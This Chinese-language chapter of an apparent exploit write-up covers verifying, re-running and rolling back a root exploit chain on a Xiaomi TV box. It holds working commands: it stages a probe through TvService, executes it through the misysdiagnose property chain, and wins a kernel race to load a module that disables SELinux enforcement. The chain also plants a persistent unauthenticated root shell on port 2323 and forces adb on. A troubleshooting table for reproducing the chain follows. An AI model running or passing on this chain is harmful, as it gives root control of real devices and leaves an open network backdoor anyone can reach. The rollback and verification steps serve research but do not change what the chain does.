# 06 · 验证、复跑与回滚

## 6.1 每一发怎么算“命中”

发射（`scripts/fire_loop.sh`）在 `/data/diagnosis/probe34.log`（由 probe 自己写）里看：

```
POLL cleared=1            ← 0466 命中（clear_tfile_check_list 跑过我们的假节点）
P9B img1=11 loop=0 setfd=0 mount=0 xattr=26 [u:object_r:vendor_file:s0] kofd=14 finit_module=0
DIAG a stuck / DIAG res: -999 -999    ← 命中后 epmutex 卡死（正常，这一轮到此为止）
```

- **`POLL cleared=1`**：这一发打到（概率 ~1/5–1/9，重试即可）。
- **`finit_module=0`**：模块被加载。之后外部查 `getenforce` = Permissive。
- **`DIAG a stuck`**：通道死了（epmutex 被占），**这一轮不能再打** → 只能重启。
- `a_ret=-1` 不算死（可以继续连发）；`DIAG a stuck` 才算。

## 6.2 发射/重跑（脚本）

```sh
# 单发（看一次日志）
sh scripts/fire.sh probe70 p70.log

# 同一 boot 内连发，直到 cleared=1（最多 12 发）
sh scripts/fire_loop.sh probe70 12
```

脚本做的事（`scripts/fire.sh`）：

1. `adb push probe70 /sdcard/probe70`
2. **stage（system_app, TvService 码3）**：
   `chmod 777 /data/diagnosis` → `cp /sdcard/probe70 /data/diagnosis/probe70` →
   `chmod 755 /data/diagnosis/probe70`
3. **fire（misysdiagnose 属性链）**：
   `setprop vendor.misysdiagnose.cmd.arguments /data/diagnosis/probe70`
   → `setprop vendor.misysdiagnose.cmd.code s`
4. 等 ~8s → `cp /data/diagnosis/probe34.log /sdcard/p70.log` → `adb pull`
5. `grep POLL cleared` / `P9` / `DIAG`

> 为什么必须这样两段：`service call TvService 3 s16 "/data/diagnosis/probe70"` 直接跑 →
> system_app 对 `xiaomi_data_file` 无 execute → **rc=126**；必须经 misysdiagnose 真身去跑
> （`/vendor/bin/misysdiagnose -s <path>` 会 exec 指定程序）。

## 6.3 重启后的验收清单

```sh
adb connect <box>:5555                 # 应该自动开（lcs_adb）
adb -s <box>:5555 shell getenforce     # Permissive
nc <box> 2323                          # 进去之后：
  id                     → uid=0(root) gid=0(root) groups=0(root) context=u:r:su:s0
  getprop ro.debuggable  → 1
  cat /proc/modules      → lcs_perm ... Live
  cat /sys/fs/selinux/enforce → 0
```

（`verify`：重启至少 2 次都对 → 持久化成立。研究时做了两次“真重启”的确认。）

## 6.4 回滚（回到原厂状态）

不需要刷机，三件东西在 /vendor（只读挂载但能 remount rw）：

```sh
su -c 'mount -o remount,rw /vendor'      # 或经 2323 root shell 直接
rm -f /vendor/etc/init/lcs_perm.rc       # 关键：删掉它 → 开机不再 insmod / 不在起 service
rm -f /vendor/lib/modules/lcs_perm.ko
rm -f /vendor/bin/lcs_adb.sh
rm -f /system/xbin/lcs_su                # 若有
sync; mount -o remount,ro /vendor
reboot
```

回滚后应该是：`getenforce` = Enforcing；adb 需手动打开；2323 关。

**只关 2323 无认证 root shell（保留其他）**：把 rc 里的 `service lcs_root …` 段删掉、
保留 early-init 和 lcs_adb → 重启。

**备份习惯**（研究时做过）：有 root 后可以直接 `dd` 台 `/dev/block/*` 的整个分区到 sdcard
（boot / recovery / bootloader / vendor / …），以便 rescue；在没有验证过的烧录通道时，
**per-partition 备份是唯一兜底**（本设备的 boot 分区是 Amlogic secure 容器，未做 AVB；
改 boot 有风险，别动）。

## 6.5 复现时最容易踩的坑（按出现频率）

| 现象 | 原因/处理 |
|---|---|
| `POLL cleared=1` 但 payload 日志里 `finit_module=0` 没出现 | 可能是 loop/ext4 那步挂到别的 loop 或 mount 失败；看 P9B 文本逐字段 |
| 连发第二次就 `DIAG a stuck` | 第一发命中后 `epmutex` 被永久占住 → 必须重启再打 |
| `service call TvService 3 s16 "<path>"` rc=126 | system_app 对 `xiaomi_data_file` 无 execute → 必须走 misysdiagnose 属性链 |
| 重启后 `/data/diagnosis` 不能进 | 权限回 `drwxrw-r--`（无 x）→ 每次先 TvService `chmod 777` |
| 重启后 adb 没开 | `com.xiaomi.mitv.settings` 开机把 `adb_enabled` 置 0 → 靠 `lcs_adb.sh` 循环设回 |
| rc 的服务没起（`/init` 报 incorrect label…） | service 缺 `seclabel u:r:su:s0`；或缺 `class core` |
| `setprop` 属性链也不动了 | 命中后 `misysdiagnose` 卡 `pipe_wait`：通道死 → 重启 |
| 出现 kernel panic | `panic_on_oops=1` ⇒ 任何 Oops 直接重启；看 `/data/log/1035_apanic_*` 的 `console-ramoops-0` |
| 模块 `finit_module=-22(EINVAL)` | 已跑到模块 init 且返回 0 自卸（`lcs_test.ko` 正常现象）；驻留模块看 `/proc/modules` |

## 6.6 怎么确认“真的是 init 域在执行”（验证手段）

- probe 里在注入前后 `cat /proc/1/comm`：payload 里 `prctl(PR_SET_NAME, "LCS-INIT")`
  → `/proc/1/comm` 会变成 `LCS-INIT`，`/proc/1/stat` 状态为 `S`。
- payload 的输出（`REC1` 结构）里带有：`/sys/fs/selinux/enforce`、`/proc/modules` 的段、`finit_module`
  返回值等 → 都在 probe34.log 的 P9B 文本区。
